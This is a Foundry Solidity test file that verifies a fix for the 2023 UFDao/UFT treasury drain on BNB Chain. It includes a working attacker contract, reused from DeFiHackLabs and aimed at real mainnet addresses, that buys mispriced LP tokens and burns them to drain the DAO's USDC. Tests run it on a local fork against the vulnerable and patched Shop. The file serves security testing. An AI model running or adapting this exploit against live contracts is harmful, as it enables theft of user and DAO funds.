// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the UFO/UFDao (UFT) treasury drain (BSC, Jan 2023).
//
// The fix (patch/fix.diff): Shop.buyPublicOffer() refuses to sell LP while the offer
// rate is below the DAO's offer-currency balance per LP token
// (rate * lp.totalSupply() >= balance * 1e18). The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/...) compiled with the
// on-chain Shop's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in
// "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-01-UFDao_exp --match-path test/UFDao_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface IRouterLike {
    function swapExactETHForTokensSupportingFeeOnTransferTokens(
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external payable;
}

interface IShopLike {
    function buyPublicOffer(address _dao, uint256 _lpAmount) external returns (bool);
    function initPublicOffer(bool _isActive, address _currency, uint256 _rate) external returns (bool);
    function publicOffers(address) external view returns (bool isActive, address currency, uint256 rate);
}

interface IUFTLike is IERC20Like {
    function burn(uint256 _amount, address[] memory _tokens, address[] memory _adapters, address[] memory _pools)
        external
        returns (bool);
}

IRouterLike constant ROUTER = IRouterLike(0x10ED43C718714eb63d5aA57B78B54704E256024E);
IShopLike constant SHOP = IShopLike(0xCA49EcF7e7bb9bBc9D1d295384663F6BA5c0e366);
IUFTLike constant UFT = IUFTLike(0xf887A2DaC0DD432997C970BCE597A94EaD4A8c25);
IERC20Like constant USDC = IERC20Like(0x8AC76a51cc950d9822D68b83fE1Ad97B32Cd580d);
address constant WBNB = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
address constant UF = 0x2101e0F648A2b5517FD2C5D9618582E9De7a651A;

/// The DeFiHackLabs attack from test/UFDao_exp.sol (testExploit), moved into its own
/// contract so it can run against both versions.
contract UFDaoAttacker {
    function run() external payable {
        address[] memory path = new address[](2);
        path[0] = WBNB;
        path[1] = address(USDC);
        ROUTER.swapExactETHForTokensSupportingFeeOnTransferTokens{value: 4 * 1e17}(
            1, path, address(this), block.timestamp
        );
        USDC.approve(address(SHOP), type(uint256).max);
        uint256 amount = USDC.balanceOf(address(this));
        SHOP.buyPublicOffer(UF, amount);
        address[] memory tokens = new address[](1);
        tokens[0] = address(USDC);
        address[] memory adapters = new address[](0);
        address[] memory pools = new address[](0);
        UFT.burn(amount, tokens, adapters, pools);
        amount = 1000 * 1e18;
        SHOP.buyPublicOffer(UF, amount);
        UFT.burn(amount, tokens, adapters, pools);
    }

    receive() external payable {}
}

contract UFDaoPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xca49ecf7e7bb9bbc9d1d295384663f6ba5c0e366.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 24_705_058);
        vm.label(address(SHOP), "SHOP");
        vm.label(address(UFT), "UFT");
        vm.label(address(USDC), "USDC");
        vm.label(UF, "UF DAO");
    }

    function _applyPatch() internal {
        vm.etch(address(SHOP), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: the unpatched Shop sells UFT at 1:1 and the treasury is drained.
    function test_vulnerable_drainsTreasury() public {
        uint256 daoBefore = USDC.balanceOf(UF);
        UFDaoAttacker attacker = new UFDaoAttacker();
        vm.deal(address(this), 1 ether);
        attacker.run{value: 0.4 ether}();
        uint256 got = USDC.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: DAO USDC before", daoBefore, 18);
        emit log_named_decimal_uint("vulnerable: DAO USDC after", USDC.balanceOf(UF), 18);
        emit log_named_decimal_uint("vulnerable: attacker USDC", got, 18);
        assertEq(got, 90_070_588_320_368_098_073_575, "attacker drains ~90,070.59 USDC");
        assertLt(USDC.balanceOf(UF), 100e18, "treasury left with dust");
    }

    /// The patched Shop: the same attack reverts on its first purchase; nothing moves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 daoBefore = USDC.balanceOf(UF);
        uint256 supplyBefore = UFT.totalSupply();
        (, , uint256 rate) = SHOP.publicOffers(UF);
        emit log_named_decimal_uint("patched: offer rate (USDC per UFT)", rate, 18);
        emit log_named_decimal_uint("patched: backing (USDC per UFT)", daoBefore * 1e18 / supplyBefore, 18);

        UFDaoAttacker attacker = new UFDaoAttacker();
        vm.deal(address(this), 1 ether);
        vm.expectRevert(bytes("Shop: offer rate below LP backing"));
        attacker.run{value: 0.4 ether}();

        emit log_named_decimal_uint("patched: DAO USDC after", USDC.balanceOf(UF), 18);
        assertEq(USDC.balanceOf(UF), daoBefore, "treasury keeps all its USDC");
        assertEq(UFT.totalSupply(), supplyBefore, "no UFT minted");
        assertEq(USDC.balanceOf(address(attacker)), 0, "attacker got nothing");
        assertEq(UFT.balanceOf(address(attacker)), 0, "attacker holds no UFT");
    }

    /// The patch keeps the shop working: once the DAO prices its offer at (or above) the
    /// treasury backing, a buyer can purchase UFT, and redeeming it returns no more than
    /// was paid.
    function test_patched_fairlyPricedOfferStillSells() public {
        _applyPatch();
        uint256 supply = UFT.totalSupply();
        uint256 fairRate = (USDC.balanceOf(UF) * 1e18 + supply - 1) / supply; // round up
        vm.prank(UF);
        SHOP.initPublicOffer(true, address(USDC), fairRate);

        address buyer = makeAddr("buyer");
        uint256 lpAmount = 1e18; // 1 UFT
        uint256 cost = lpAmount * fairRate / 1e18;
        deal(address(USDC), buyer, cost);

        vm.startPrank(buyer);
        USDC.approve(address(SHOP), cost);
        assertTrue(SHOP.buyPublicOffer(UF, lpAmount), "fair purchase succeeds");
        assertEq(UFT.balanceOf(buyer), lpAmount, "buyer receives 1 UFT");
        assertEq(USDC.balanceOf(buyer), 0, "buyer paid the offer price");

        address[] memory tokens = new address[](1);
        tokens[0] = address(USDC);
        UFT.burn(lpAmount, tokens, new address[](0), new address[](0));
        vm.stopPrank();

        uint256 redeemed = USDC.balanceOf(buyer);
        emit log_named_decimal_uint("patched: paid for 1 UFT", cost, 18);
        emit log_named_decimal_uint("patched: redeemed for 1 UFT", redeemed, 18);
        assertLe(redeemed, cost, "redeeming returns no more than was paid");
        assertGt(redeemed, cost * 999 / 1000, "and the buyer's own deposit comes back");
    }
}
